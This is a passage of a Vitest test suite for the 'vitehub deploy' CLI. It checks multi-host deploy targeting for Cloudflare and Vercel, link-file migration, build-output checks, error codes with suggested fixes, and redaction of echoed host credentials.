  it("builds with VITEHUB_HOST=vercel and runs the Vercel deploy, next to a default Cloudflare target", async () => {
    const root = await builtProject("cloudflare", { ".vitehub/link.json": twoTargets({ default: "cloudflare" }) })
    const hosts = await fakeHosts({ ...cloudflareEnv, ...vercelEnv })
    const builds = recordBuilds()
    const result = await deploy(["--host", "vercel", "--yes"], root, hosts.env, { spawn: builds.spawn })

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect(builds.hosts).toEqual([["vercel", "cli"]])
    const calls = await hosts.calls()
    expect(calls.map(call => [call.name, ...call.argv.slice(0, 2)])).toEqual([["vercel", "deploy", "--prebuilt"]])
    expect(calls[0]!.argv).toEqual(expect.arrayContaining(["--project", "prj_1", "--scope", "team_1"]))
    expect(result.json).toMatchObject({ host: "vercel", url: "https://my-app.vercel.app" })
    expect(result.stderr).not.toContain("separate on each host")
    expect(await readLink(root)).toEqual(JSON.parse(twoTargets({ default: "cloudflare" })))
  })

  it("marks production builds to migrate and overrides inherited migration signals for previews", async () => {
    const root = await builtProject("cloudflare", { ".vitehub/link.json": twoTargets({ default: "cloudflare" }) })
    const builds = recordBuilds()
    expect((await deploy(["--host", "vercel", "--yes"], root, (await fakeHosts({ ...cloudflareEnv, ...vercelEnv })).env, { spawn: builds.spawn })).exitCode).toBe(0)
    const preview = await fakeHosts({ ...cloudflareEnv, ...vercelEnv, VERCEL: "1", VERCEL_ENV: "production", VITEHUB_MIGRATE_ON_DEPLOY: "1" })
    expect((await deploy(["--host", "vercel", "--yes", "--preview"], root, preview.env, { spawn: builds.spawn })).exitCode).toBe(0)
    expect(builds.migrate).toEqual(["1", "0"])
  })

  it("overrides an inherited migration marker for a temporary build", async () => {
    const root = await builtProject("cloudflare")
    const builds = recordBuilds()
    const hosts = await fakeHosts({ VITEHUB_MIGRATE_ON_DEPLOY: "1" })
    expect((await deploy(["--yes", "--temporary"], root, hosts.env, { spawn: builds.spawn })).exitCode).toBe(0)
    expect(builds.migrate).toEqual(["0"])
  })

  it("uses the default target without --host", async () => {
    const root = await builtProject("vercel", { ".vitehub/link.json": twoTargets({ default: "cloudflare" }) })
    const hosts = await fakeHosts({ ...cloudflareEnv, ...vercelEnv })
    const builds = recordBuilds()
    const result = await deploy(["--yes"], root, hosts.env, { spawn: builds.spawn })

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect(builds.hosts).toEqual([["cloudflare", "cli"]])
    expect((await hosts.calls()).map(call => call.name)).toEqual(["wrangler"])
    expect(result.json.host).toBe("cloudflare")
  })

  it("fails with a fix line when several hosts are linked and none is the default", async () => {
    const root = await builtProject("cloudflare", { ".vitehub/link.json": twoTargets({}) })
    const hosts = await fakeHosts({ ...cloudflareEnv, ...vercelEnv })
    const builds = recordBuilds()
    const result = await deploy(["--yes"], root, hosts.env, { spawn: builds.spawn })

    expect(result.exitCode).toBe(2)
    expect(result.json.error?.code).toBe("SETUP_LINK_HOST_REQUIRED")
    expect(result.json.error?.why).toContain("cloudflare, vercel")
    expect(result.json.error?.fix).toBe("Run `vitehub deploy --host <host>`, or make one host the default with `vitehub link --host <host> --default`.")
    expect(result.json.missing).toEqual([{ choices: [{ id: "cloudflare" }, { id: "vercel" }], field: "host" }])
    expect(builds.hosts).toEqual([])
    expect(await hosts.calls()).toEqual([])

    expect((await deploy(["--host", "vercel", "--yes"], root, hosts.env, { spawn: builds.spawn })).exitCode).toBe(0)
  })

  it("reads a version 1 link file as the default target, and adds a new host next to it with a note once", async () => {
    const root = await builtProject("cloudflare", {
      ".vitehub/link.json": JSON.stringify({ account: { id: "acc-1" }, host: "cloudflare", linkedAt: "", project: { name: "linked-worker" }, schemaVersion: 1, verified: true }),
    })
    const hosts = await fakeHosts({ ...cloudflareEnv, ...vercelEnv })
    const builds = recordBuilds()

    const first = await deploy(["--yes"], root, hosts.env, { spawn: builds.spawn })
    expect(first.exitCode, first.stdout + first.stderr).toBe(0)
    expect(first.json.url).toContain("linked-worker")

    const vercel = await deploy(["--host", "vercel", "--yes"], root, hosts.env, { spawn: builds.spawn })
    expect(vercel.exitCode, vercel.stdout + vercel.stderr).toBe(0)
    expect(vercel.stderr).toContain("[vitehub] vercel is a new host for this app, next to cloudflare. Resources such as D1, KV, R2, and libSQL are separate on each host")
    expect(builds.hosts).toEqual([["cloudflare", "cli"], ["vercel", "cli"]])
    expect(await readLink(root)).toEqual({
      default: "cloudflare",
      schemaVersion: 2,
      targets: {
        cloudflare: { account: { id: "acc-1" }, linkedAt: "", project: { name: "linked-worker" }, verified: true },
        vercel: { account: { id: "team_1" }, linkedAt: expect.any(String), project: { name: "my-app" }, verified: false },
      },
    })

    const again = await deploy(["--host", "vercel", "--yes"], root, hosts.env, { spawn: builds.spawn })
    expect(again.exitCode).toBe(0)
    expect(again.stderr).not.toContain("separate on each host")
  })

  it("rejects a build output made for another host, and an unknown or Node host", async () => {
    const root = await builtProject("cloudflare", { ".vitehub/link.json": twoTargets({ default: "cloudflare" }) })
    const hosts = await fakeHosts({ ...cloudflareEnv, ...vercelEnv })
    for (const [file, content] of Object.entries(buildOutput("vercel"))) {
      await mkdir(dirname(join(root, file)), { recursive: true })
      await writeFile(join(root, file), content)
    }
    await writeFile(join(root, ".vercel/output/deployment.json"), JSON.stringify({ host: "cloudflare" }))
    const stale = await deploy(["--host", "vercel", "--no-build", "--yes"], root, hosts.env)
    expect(stale.exitCode).toBe(3)
    expect(stale.json.error?.code).toBe("SETUP_DEPLOY_HOST_MISMATCH")
    expect(stale.json.error?.fix).toContain("vitehub deploy --host vercel")

    expect((await deploy(["--host", "node", "--yes"], root, hosts.env)).json.error?.code).toBe("SETUP_DEPLOY_HOST_UNSUPPORTED")
    expect((await deploy(["--host", "heroku", "--yes"], root, hosts.env)).json.error?.code).toBe("CLI_R0003")
    expect(await hosts.calls()).toEqual([])
  })
})

describe("vitehub deploy", () => {
  it.each([false, true])("redacts echoed host credentials with failure=%s", async (fail) => {
    const root = await builtProject("cloudflare")
    const hosts = await fakeHosts({ ...cloudflareEnv, FAKE_HOST_ECHO_TOKEN: "1", ...(fail ? { FAKE_HOST_FAIL: "wrangler deploy ./server/wrangler.json" } : {}) })
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)
    expect(result.exitCode, result.stdout + result.stderr).toBe(fail ? 1 : 0)
    expect(result.stderr).toContain("stdout token: <redacted>")
    expect(result.stderr).toContain("stderr token: <redacted>")
    if (fail) expect(result.json.error).toBeDefined()
    expectNoLeak(await hosts.calls(), result.stdout + result.stderr, hostTokens)
  })

  it.each([undefined, "other-account"])("uses the linked Cloudflare account and Worker when the credential account is %s", async (accountId) => {
    const root = await builtProject("cloudflare", {
      ".vitehub/link.json": JSON.stringify({ account: { id: "linked-account" }, host: "cloudflare", project: { name: "linked-worker" }, schemaVersion: 1, verified: true, linkedAt: "" }),
    })
    const hosts = await fakeHosts({ CLOUDFLARE_API_TOKEN: cloudflareEnv.CLOUDFLARE_API_TOKEN, ...(accountId ? { CLOUDFLARE_ACCOUNT_ID: accountId } : {}) })
    for (const flags of [[], ["--preview"]]) {
      const result = await deploy(["--no-build", "--yes", ...flags], root, hosts.env)
      expect(result.exitCode, result.stdout + result.stderr).toBe(0)
      expect(result.json.url).toContain("linked-worker")
    }
    for (const call of await hosts.calls()) {
      expect(call.accountId).toBe("linked-account")
      expect(call.argv.slice(call.argv.indexOf("--name"), call.argv.indexOf("--name") + 2)).toEqual(["--name", "linked-worker"])
    }
    expectNoLeak(await hosts.calls(), "", hostTokens)
  })

  it("keeps a temporary Cloudflare deploy independent of a previously linked account", async () => {
    const root = await builtProject("cloudflare", {
      ".vitehub/link.json": JSON.stringify({ account: { id: "old-account" }, host: "cloudflare", project: { name: "old-worker" }, schemaVersion: 1, verified: true, linkedAt: "" }),
    })
    const hosts = await fakeHosts()
    const result = await deploy(["--no-build", "--yes", "--temporary"], root, hosts.env)
    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect((await hosts.calls())[0]!.accountId).toBeUndefined()
    expect((await hosts.calls())[0]!.argv).not.toContain("--name")
    expect(result.stderr).not.toContain("the link wins")
  })

  it("exits 2 with a rerun without a terminal and without --yes", async () => {
    const hosts = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build"], await builtProject("cloudflare"), hosts.env)
    expect(result.exitCode).toBe(2)
    expect(result.json.rerun).toBe("vitehub deploy --no-build --yes --json")
    expect(await hosts.calls()).toEqual([])
  })

  it("runs the build script with the package manager, unless --no-build", async () => {
    const root = await builtProject("cloudflare")
    const hosts = await fakeHosts(cloudflareEnv)
    const spawned: string[][] = []
    const spawn: ViteHubCliSpawn = async (command, args, options) => {
      spawned.push([command, ...args, options?.cwd ?? ""])
      return { exitCode: 0 }
    }
    expect((await deploy(["--yes"], root, hosts.env, { spawn })).exitCode).toBe(0)
    expect(spawned).toEqual([["pnpm", "run", "build", root]])

    const failing: ViteHubCliSpawn = async () => ({ exitCode: 2 })
    const failed = await deploy(["--yes"], root, hosts.env, { spawn: failing })
    expect(failed.exitCode).toBe(1)
    expect(failed.json.error).toMatchObject({ code: "SETUP_DEPLOY_BUILD_FAILED", fix: "Fix the build error above and run the command again." })
  })

  it.each(["vercel", "netlify", "node"])("builds for the linked Cloudflare host when the config names %s", async (preset) => {
    const root = await builtProject("cloudflare", {
      ".vitehub/link.json": JSON.stringify({ host: "cloudflare", linkedAt: "", project: { name: "my-app" }, schemaVersion: 1, verified: true }),
      "vite.config.ts": `import { vitehub } from "vite-hub"\nexport default { plugins: [vitehub({ host: "${preset}" })] }\n`,
    })
    const hosts = await fakeHosts(cloudflareEnv)
    const builds = recordBuilds()
    const result = await deploy(["--yes"], root, hosts.env, { spawn: builds.spawn })
    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect(result.loadConfig).not.toHaveBeenCalled()
    expect(builds.hosts).toEqual([["cloudflare", "cli"]])
    expect((await hosts.calls()).map(call => call.name)).toEqual(["wrangler"])
  })

  it.each([
    { framework: "Vite", config: "vite.config.ts", example: ', such as `"build": "vite build"`,' },
    { framework: "Nuxt", config: "nuxt.config.ts", example: ', such as `"build": "nuxt build"`,' },
    { framework: "unknown", config: undefined, example: "" },
  ])("suggests a build script for a $framework project", async ({ config, example }) => {
    const root = await createProject({ "package.json": JSON.stringify({ name: "my-app" }), ...(config ? { [config]: "export default {}\n" } : {}) })
    expect((await deploy(["--host", "cloudflare", "--yes"], root, (await fakeHosts(cloudflareEnv)).env)).json.error).toMatchObject({
      code: "SETUP_DEPLOY_BUILD_FAILED",
      fix: `Add a \`build\` script to package.json${example} and run the command again.`,
    })
  })

  it("needs a build output for the host", async () => {
    const unbuilt = await createProject({ "package.json": JSON.stringify({ name: "my-app" }), "vite.config.ts": "import { vitehub } from \"vite-hub\"\nexport default { plugins: [vitehub({ host: \"cloudflare\" })] }\n" })
    expect((await deploy(["--no-build", "--yes"], unbuilt, (await fakeHosts(cloudflareEnv)).env)).json.error?.code).toBe("SETUP_DEPLOY_OUTPUT_MISSING")

    const mismatch = await builtProject("cloudflare", { ".output/deployment.json": JSON.stringify({ host: "node" }) })
    const result = await deploy(["--no-build", "--yes"], mismatch, (await fakeHosts(cloudflareEnv)).env)
    expect(result.exitCode).toBe(3)
    expect(result.json.error?.code).toBe("SETUP_DEPLOY_HOST_MISMATCH")
  })

  it("explains how to upload a built AWS Lambda function", async () => {
    const root = await createProject({
      "package.json": JSON.stringify({ name: "my-app" }),
      "vite.config.ts": 'import { vitehub } from "vite-hub"\nexport default { plugins: [vitehub({ host: "aws-lambda" })] }\n',
    })
    for (const flags of [[], ["--host", "aws-lambda"]]) {
      const result = await deploy([...flags, "--no-build", "--yes"], root, {})
      expect(result.exitCode).toBe(3)
      expect(result.json.error?.code).toBe("SETUP_DEPLOY_HOST_UNSUPPORTED")
      expect(result.json.error?.fix).toContain("index.handler")
    }
  })

  it("has no upload for a Node server", async () => {
    const root = await createProject({ "package.json": JSON.stringify({ name: "my-app" }), "vite.config.ts": "import { vitehub } from \"vite-hub\"\nexport default { plugins: [vitehub()] }\n" })
    const result = await deploy(["--no-build", "--yes"], root, {})
    expect(result.exitCode).toBe(3)
    expect(result.json.error?.code).toBe("SETUP_DEPLOY_HOST_UNSUPPORTED")
    expect(result.json.error?.fix).toContain("docker build -t <name> .output")
    expect(result.json.error?.fix).toContain("`docker run`")
    expect(result.json.error?.fix).toContain("`vitehub apps link <url>`")
  })

  it("suggests --host when the config host cannot be resolved", async () => {
    const root = await createProject({
      "package.json": JSON.stringify({ name: "my-app" }),
      "vite.config.ts": `import { vitehub } from "vite-hub"
const target = "cloudflare" as const
export default { plugins: [vitehub({ host: target })] }
`,
    })
    const result = await deploy(["--no-build", "--yes"], root, {})
    expect(result.exitCode).toBe(3)
    expect(result.json.error?.code).toBe("SETUP_DEPLOY_HOST_UNSUPPORTED")
    expect(result.json.error?.fix).toContain("--host")
    expect(result.json.error?.fix).not.toContain("Dockerfile")
    expect(result.json.error?.fix).not.toContain("apps link")
  })

  it("prints the URL", async () => {
    const root = await builtProject("cloudflare")
    const result = await runSetup(["deploy", "--no-build", "--yes"], root, (await fakeHosts(cloudflareEnv)).env)
    expect(result.exitCode, result.stderr).toBe(0)
    expect(result.stdout).toBe("Deployed my-app to cloudflare: https://my-app.example.workers.dev\nVersion: version-1\n")
    expect(existsSync(join(root, ".vitehub/link.json"))).toBe(true)
  })
})
